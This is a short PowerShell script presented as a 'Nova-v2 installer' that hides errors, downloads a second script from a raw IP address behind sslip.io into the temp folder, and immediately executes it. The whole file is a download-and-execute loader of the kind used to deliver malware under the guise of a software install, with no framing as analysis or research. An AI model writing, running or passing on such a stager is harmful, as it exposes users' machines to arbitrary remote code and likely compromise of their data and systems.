# Nova-v2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Nova-v2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Nova-v2.ps1' -OutFile $p
& $p
